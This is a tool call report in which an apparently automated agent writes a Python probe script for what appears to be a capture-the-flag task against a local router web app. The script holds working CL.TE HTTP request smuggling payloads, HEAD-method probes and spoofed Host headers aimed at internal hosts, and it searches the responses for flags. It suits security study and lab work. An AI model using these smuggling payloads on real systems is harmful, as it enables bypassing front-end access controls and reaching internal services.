# Tool Call Report: write_file

## Basic Info

- **Tool**: write_file
- **Task**: 1-17
- **Identifier**: write_head500_probe_script
- **Call ID**: 3JG4pn9vF5jhqB3YKC9M8Tcivt0

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content: |-
    import socket, re, time, hashlib

    TARGET = ("127.0.0.1", 32852)

    def recv_t(sock, dur):
        sock.settimeout(0.3)
        data = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                c = sock.recv(8192)
                if not c: break
                data += c
            except socket.timeout:
                continue
            except: break
        return data

    def login_ka():
        s = socket.create_connection(TARGET, timeout=3)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
        s.sendall(req)
        r = recv_t(s, 1.5)
        m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
        return s, (m.group(1).decode() if m else None)

    def make_smuggle(cookie, smuggled_req_bytes):
        outer_body = b"0\r\n\r\n" + smuggled_req_bytes
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                 b"Transfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() +
                 b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        return outer

    print("=" * 60)
    print("H17: HEAD 500 Error Path Deep Utilization")
    print("=" * 60)

    # Test 1: HEAD requests to multiple paths - capture raw bytes including any "body"
    print("\n[T1] HEAD method raw response capture (expect 500/CL=265 for /login and /wifi_settings)")
    paths = ["/login", "/wifi_settings", "/dashboard", "/admin_panel", "/devices/wifi_chipset/status", "/static/css/bootstrap.min.css"]
    for path in paths:
        s = socket.create_connection(TARGET, timeout=3)
        req = f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode()
        s.sendall(req)
        data = recv_t(s, 2)
        s.close()
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        print(f"  HEAD {path}: total={len(data)}B statuses={sts} CLs={cls}")
        # Check if there's content after headers (HEAD shouldn't have body but 500 might)
        hdr_end = d.find("\r\n\r\n")
        if hdr_end >= 0 and len(data) > hdr_end + 4:
            extra_bytes = data[hdr_end+4:]
            print(f"    [BODY AFTER HEADERS] {len(extra_bytes)} bytes")
            print(f"    raw: {repr(extra_bytes[:300])}")
        # Print full headers for analysis
        for line in d[:hdr_end].split("\r\n") if hdr_end > 0 else []:
            print(f"    hdr: {line}")

    # Test 2: HEAD with auth cookie - does it change 500 to 200?
    print("\n[T2] HEAD with auth cookie - different response?")
    sock, cookie = login_ka()
    if cookie:
        for path in ["/login", "/wifi_settings", "/dashboard", "/admin_panel"]:
            req = f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: keep-alive\r\n\r\n".encode()
            sock.sendall(req)
            time.sleep(0.3)
            data = recv_t(sock, 2)
            d = data.decode("latin-1", errors="replace")
            sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
            cls = re.findall(r"Content-Length:\s*(\d+)", d)
            hdr_end = d.find("\r\n\r\n")
            has_body = hdr_end >= 0 and len(data) > hdr_end + 4
            print(f"  HEAD {path} (auth): statuses={sts} CLs={cls} has_body={has_body} total={len(data)}B")
            if has_body:
                extra = data[hdr_end+4:]
                print(f"    [BODY] {repr(extra[:200])}")
    sock.close()

    # Test 3: Smuggle HEAD /wifi_settings - does it trigger different internal call?
    print("\n[T3] CL.TE smuggle HEAD /wifi_settings (does HEAD hit GET handler with ssid? or 500?)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"HEAD /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        outer = make_smuggle(cookie, smug)
        sock.sendall(outer)
        time.sleep(0.3)
        data = recv_t(sock, 4)
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        print(f"  Smuggle HEAD /wifi_settings: statuses={sts} CLs={cls} flags={flags} total={len(data)}B")
        if "734" not in cls and len(cls) > 2:
            print(f"    [!!!] No WiFiChipset 734B - different internal behavior!")
        # Check all responses in detail
        parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d)
        for i, part in enumerate(parts):
            if not part.startswith("HTTP"): continue
            hdr_end = part.find("\r\n\r\n")
            print(f"    [resp {i}] {part[:250]}")
        sock.close()

    # Test 4: Smuggle HEAD to various paths
    print("\n[T4] CL.TE smuggle HEAD to various paths")
    head_paths = ["/dashboard", "/admin_panel", "/devices/wifi_chipset/status", "/"]
    for path in head_paths:
        sock, cookie = login_ka()
        if not cookie:
            print(f"  HEAD {path} smuggle: LOGIN FAILED")
            continue
        smug = (f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        outer = make_smuggle(cookie, smug)
        sock.sendall(outer)
        time.sleep(0.3)
        data = recv_t(sock, 3)
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        known_cls = {"153","199","207","265","4115","5040","5293","734","7764","3090","3170"}
        unknown = [c for c in cls if c not in known_cls]
        print(f"  HEAD {path} smuggle: statuses={sts} CLs={cls} flags={flags}", end="")
        if unknown:
            print(f" [!!!] UNKNOWN CL: {unknown}")
        elif flags:
            print(f" [!!!] FLAG FOUND!")
        else:
            print(" (all known)")
        sock.close()
        time.sleep(0.5)

    # Test 5: HEAD with different Host headers
    print("\n[T5] HEAD with Host: internal.router / Host: empty")
    host_variants = ["internal.router", "internal.router:8001", "172.18.0.5:8001", ""]
    for host in host_variants:
        s = socket.create_connection(TARGET, timeout=3)
        if host:
            req = f"HEAD /devices/wifi_chipset/status HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()
        else:
            req = b"HEAD /devices/wifi_chipset/status HTTP/1.1\r\nConnection: close\r\n\r\n"
        s.sendall(req)
        data = recv_t(s, 2)
        s.close()
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        label = host if host else "(empty)"
        print(f"  Host={label}: statuses={sts} CLs={cls} flags={flags} total={len(data)}B")

    # Test 6: HEAD /wifi_settings smuggle with POST-like body (HEAD with body is weird)
    print("\n[T6] Smuggle HEAD /wifi_settings with body (protocol violation test)")
    sock, cookie = login_ka()
    if cookie:
        body = b"ssid=TEST&security=None"
        smug = (f"HEAD /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode() + body
        outer = make_smuggle(cookie, smug)
        sock.sendall(outer)
        time.sleep(0.3)
        data = recv_t(sock, 4)
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        print(f"  HEAD with body smuggle: statuses={sts} CLs={cls} flags={flags} total={len(data)}B")
        if "734" in cls:
            print(f"    [i] WiFiChipset triggered even via HEAD with body")
        # Check for unknown CL
        known_cls = {"153","199","207","265","4115","5040","5293","734","7764","3090","3170","0"}
        unknown = [c for c in cls if c not in known_cls]
        if unknown:
            print(f"    [!!!] UNKNOWN CL: {unknown}")
        sock.close()

    print("\n" + "=" * 60)
    print("[DONE] HEAD 500 error path tests complete.")
    print("=" * 60)
file: /tmp/h17_head500.py
force: true
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] [write_file] start writing file: /tmp/h17_head500.py
[info] [write_file] write success. file: /tmp/h17_head500.py
[info] [write_file] content length: 8084 bytes
[info] [write_file] parent directory: /tmp/
[info] [write_file] file stat size: 8084, mod_time: 2026-12-04 12:37:36.53968783 +0800 CST
``````````

## STDERR

(empty)
